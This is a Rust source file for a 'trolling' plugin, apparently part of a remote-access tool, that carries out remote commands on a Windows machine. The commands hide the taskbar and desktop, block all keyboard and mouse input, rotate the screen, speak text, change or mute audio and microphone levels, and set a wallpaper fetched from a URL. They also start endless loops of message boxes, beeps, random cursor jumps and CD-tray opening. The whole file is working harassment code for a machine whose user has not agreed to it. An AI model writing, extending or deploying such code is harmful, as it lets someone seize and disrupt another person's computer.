use crate::plugins::Plugin;
use anyhow::Result;
use async_trait::async_trait;
use bincode::deserialize;
use shared::models::trolling::*;
use shared::protocol::command::*;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use tokio::sync::RwLock;

pub struct TrollPlugin {
    pub loops_active: Arc<RwLock<std::collections::HashMap<String, Arc<AtomicBool>>>>,
}

impl TrollPlugin {
    #[must_use]
    pub fn new() -> Self {
        Self {
            loops_active: Arc::new(RwLock::new(std::collections::HashMap::new())),
        }
    }
}

impl Default for TrollPlugin {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl Plugin for TrollPlugin {
    fn id(&self) -> u16 {
        PLUGIN_TROLLING
    }

    fn name(&self) -> &'static str {
        "trolling"
    }

    async fn handle_message(&self, action_id: u16, payload: &[u8]) -> Result<Option<Vec<u8>>> {
        match action_id {
            ACTION_SET_OVERLAY => {
                tracing::warn!("ACTION_SET_OVERLAY received but not yet implemented ({}B payload)", payload.len());
                Ok(None)
            }
            ACTION_SET_TASKBAR => {
                let req: TaskbarRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::UI::WindowsAndMessaging::{FindWindowW, ShowWindow, SW_HIDE, SW_SHOW};
                    use windows::core::w;
                    unsafe {
                        let hwnd = FindWindowW(w!("Shell_TrayWnd"), None);
                        let hwnd_sec = FindWindowW(w!("Shell_SecondaryTrayWnd"), None);
                        if hwnd.0 != 0 {
                            let _ = ShowWindow(hwnd, if req.hidden { SW_HIDE } else { SW_SHOW });
                        }
                        if hwnd_sec.0 != 0 {
                            let _ = ShowWindow(hwnd_sec, if req.hidden { SW_HIDE } else { SW_SHOW });
                        }
                    }
                }
                Ok(None)
            }
            ACTION_SET_DESKTOP => {
                let req: DesktopRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::UI::WindowsAndMessaging::{FindWindowW, ShowWindow, SW_HIDE, SW_SHOW};
                    use windows::core::w;
                    unsafe {
                        let hwnd = FindWindowW(w!("Progman"), None);
                        if hwnd.0 != 0 {
                            let _ = ShowWindow(hwnd, if req.hidden { SW_HIDE } else { SW_SHOW });
                        }
                    }
                }
                Ok(None)
            }
            ACTION_SET_INPUT_LOCK => {
                let req: InputLockRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::UI::Input::KeyboardAndMouse::BlockInput;
                    unsafe {
                        let _ = BlockInput(req.locked);
                    }
                }
                Ok(None)
            }
            ACTION_SET_ROTATION => {
                let req: RotationRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::Graphics::Gdi::{ChangeDisplaySettingsW, EnumDisplaySettingsW, DEVMODEW, CDS_UPDATEREGISTRY, ENUM_CURRENT_SETTINGS, DMDO_DEFAULT, DMDO_90, DMDO_180, DMDO_270};
                    let mut devmode = DEVMODEW::default();
                    devmode.dmSize = std::mem::size_of::<DEVMODEW>() as u16;
                    unsafe {
                        if EnumDisplaySettingsW(None, ENUM_CURRENT_SETTINGS, &mut devmode).as_bool() {
                            devmode.Anonymous1.Anonymous2.dmDisplayOrientation = match req.rotation {
                                90 => DMDO_90,
                                180 => DMDO_180,
                                270 => DMDO_270,
                                _ => DMDO_DEFAULT,
                            };
                            ChangeDisplaySettingsW(Some(&devmode), CDS_UPDATEREGISTRY);
                        }
                    }
                }
                Ok(None)
            }
            ACTION_TTS_SPEAK => {
                let req: TtsRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::System::Com::{CoInitializeEx, CoCreateInstance, COINIT_APARTMENTTHREADED, CLSCTX_ALL};
                    use windows::Win32::Media::Speech::{SpVoice, ISpVoice, SPF_DEFAULT};
                    use windows::core::HSTRING;
                    unsafe {
                        let init_res = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
                        if let Ok(voice) = CoCreateInstance::<_, ISpVoice>(&SpVoice, None, CLSCTX_ALL) {
                            let text_hstring = HSTRING::from(&req.text);
                            let _ = voice.Speak(&text_hstring, SPF_DEFAULT.0 as u32, None);
                        }
                        if init_res.is_ok() {
                            use windows::Win32::System::Com::CoUninitialize;
                            CoUninitialize();
                        }
                    }
                }
                Ok(None)
            }
            ACTION_SET_VOLUME => {
                let req: VolumeRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::Media::Audio::Endpoints::IAudioEndpointVolume;
                    use windows::Win32::Media::Audio::{eRender, eConsole};
                    use windows::Win32::System::Com::{CoInitializeEx, CoCreateInstance, COINIT_APARTMENTTHREADED, CLSCTX_ALL};
                    use windows::Win32::Media::Audio::IMMDeviceEnumerator;
                    use windows::Win32::Media::Audio::MMDeviceEnumerator;
                    unsafe {
                        let init_res = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
                        if let Ok(enumerator) = CoCreateInstance::<_, IMMDeviceEnumerator>(&MMDeviceEnumerator, None, CLSCTX_ALL)
                            && let Ok(device) = enumerator.GetDefaultAudioEndpoint(eRender, eConsole)
                                && let Ok(volume) = device.Activate::<IAudioEndpointVolume>(CLSCTX_ALL, None) {
                                    let level_f32 = (req.level as f32) / 100.0;
                                    let _ = volume.SetMasterVolumeLevelScalar(level_f32, std::ptr::null());
                                    let _ = volume.SetMute(req.mute, std::ptr::null());
                                }
                        if init_res.is_ok() {
                            use windows::Win32::System::Com::CoUninitialize;
                            CoUninitialize();
                        }
                    }
                }
                Ok(None)
            }
            ACTION_SET_MIC => {
                let req: MicRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::Media::Audio::Endpoints::IAudioEndpointVolume;
                    use windows::Win32::Media::Audio::{eCapture, eConsole};
                    use windows::Win32::System::Com::{CoInitializeEx, CoCreateInstance, COINIT_APARTMENTTHREADED, CLSCTX_ALL};
                    use windows::Win32::Media::Audio::IMMDeviceEnumerator;
                    use windows::Win32::Media::Audio::MMDeviceEnumerator;
                    unsafe {
                        let init_res = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
                        if let Ok(enumerator) = CoCreateInstance::<_, IMMDeviceEnumerator>(&MMDeviceEnumerator, None, CLSCTX_ALL)
                            && let Ok(device) = enumerator.GetDefaultAudioEndpoint(eCapture, eConsole)
                                && let Ok(volume) = device.Activate::<IAudioEndpointVolume>(CLSCTX_ALL, None) {
                                    let level_f32 = (req.level as f32) / 100.0;
                                    let _ = volume.SetMasterVolumeLevelScalar(level_f32, std::ptr::null());
                                    let _ = volume.SetMute(req.mute, std::ptr::null());
                                }
                        if init_res.is_ok() {
                            use windows::Win32::System::Com::CoUninitialize;
                            CoUninitialize();
                        }
                    }
                }
                Ok(None)
            }
            ACTION_SET_WALLPAPER => {
                let req: WallpaperRequest = deserialize(payload)?;
                #[cfg(windows)]
                {
                    use windows::Win32::UI::WindowsAndMessaging::{SystemParametersInfoW, SPI_SETDESKWALLPAPER, SPIF_UPDATEINIFILE, SPIF_SENDCHANGE};
                    use windows::core::HSTRING;
                    
                    if req.action == "set" {
                        let url = req.url.clone();
                        tokio::spawn(async move {
                            if let Ok(resp) = reqwest::get(&url).await
                                && let Ok(bytes) = resp.bytes().await {
                                    let mut path = std::env::temp_dir();
                                    let ts = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs();
                                    path.push(format!("wallpaper_{}.jpg", ts));
                                    if std::fs::write(&path, bytes).is_ok() {
                                        unsafe {
                                            let h_path = HSTRING::from(path.to_string_lossy().as_ref());
                                            let _ = SystemParametersInfoW(
                                                SPI_SETDESKWALLPAPER,
                                                0,
                                                Some(h_path.as_ptr() as _),
                                                SPIF_UPDATEINIFILE | SPIF_SENDCHANGE,
                                            );
                                        }
                                    }
                                }
                        });
                    }
                }
                Ok(None)
            }
            ACTION_SET_LOOP => {
                let req: LoopRequest = deserialize(payload)?;
                let mut locks = self.loops_active.write().await;
                if req.active {
                    let token = Arc::new(AtomicBool::new(true));
                    locks.insert(req.loop_type.clone(), token.clone());
                    
                    let loop_type = req.loop_type.clone();
                    tokio::spawn(async move {
                        let mut cd_open = false;
                        while token.load(Ordering::SeqCst) {
                            if loop_type == "msgbox" {
                                #[cfg(windows)]
                                {
                                    use windows::Win32::UI::WindowsAndMessaging::{MessageBoxW, MB_OK};
                                    use windows::core::w;
                                    std::thread::spawn(|| {
                                        unsafe {
                                            let _ = MessageBoxW(None, w!("You have been trolled!"), w!("Warning"), MB_OK);
                                        }
                                    });
                                }
                            } else if loop_type == "beep" {
                                #[cfg(windows)]
                                {
                                    use windows::Win32::UI::WindowsAndMessaging::MESSAGEBOX_STYLE;
                                    use windows::Win32::System::Diagnostics::Debug::MessageBeep;
                                    unsafe { let _ = MessageBeep(MESSAGEBOX_STYLE(0xFFFFFFFF)); }
                                }
                            } else if loop_type == "crazy_mouse" {
                                #[cfg(windows)]
                                {
                                    use windows::Win32::UI::WindowsAndMessaging::{SetCursorPos, GetSystemMetrics, SM_CXSCREEN, SM_CYSCREEN};
                                    unsafe {
                                        let w = GetSystemMetrics(SM_CXSCREEN);
                                        let h = GetSystemMetrics(SM_CYSCREEN);
                                        // Random coordinate using standard time as seed just for chaos
                                        let ts = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().subsec_nanos();
                                        let x = (ts % (w as u32).max(1)) as i32;
                                        let y = ((ts / 100) % (h as u32).max(1)) as i32;
                                        let _ = SetCursorPos(x, y);
                                    }
                                }
                            } else if loop_type == "cdopen" {
                                #[cfg(windows)]
                                {
                                    use windows::Win32::Media::Multimedia::{mciSendStringW};
                                    use windows::core::w;
                                    unsafe {
                                        if cd_open {
                                            let _ = mciSendStringW(w!("set cdaudio door closed"), None, None);
                                        } else {
                                            let _ = mciSendStringW(w!("set cdaudio door open"), None, None);
                                        }
                                        cd_open = !cd_open;
                                    }
                                }
                            }
                            tokio::time::sleep(tokio::time::Duration::from_millis(if loop_type == "crazy_mouse" { 50 } else if loop_type == "cdopen" { 4000 } else { 100 })).await;
                        }
                    });
                } else {
                    if let Some(token) = locks.get(&req.loop_type) {
                        token.store(false, Ordering::SeqCst);
                    }
                    locks.remove(&req.loop_type);
                }
                Ok(None)
            }
            _ => Ok(None),
        }
    }
}
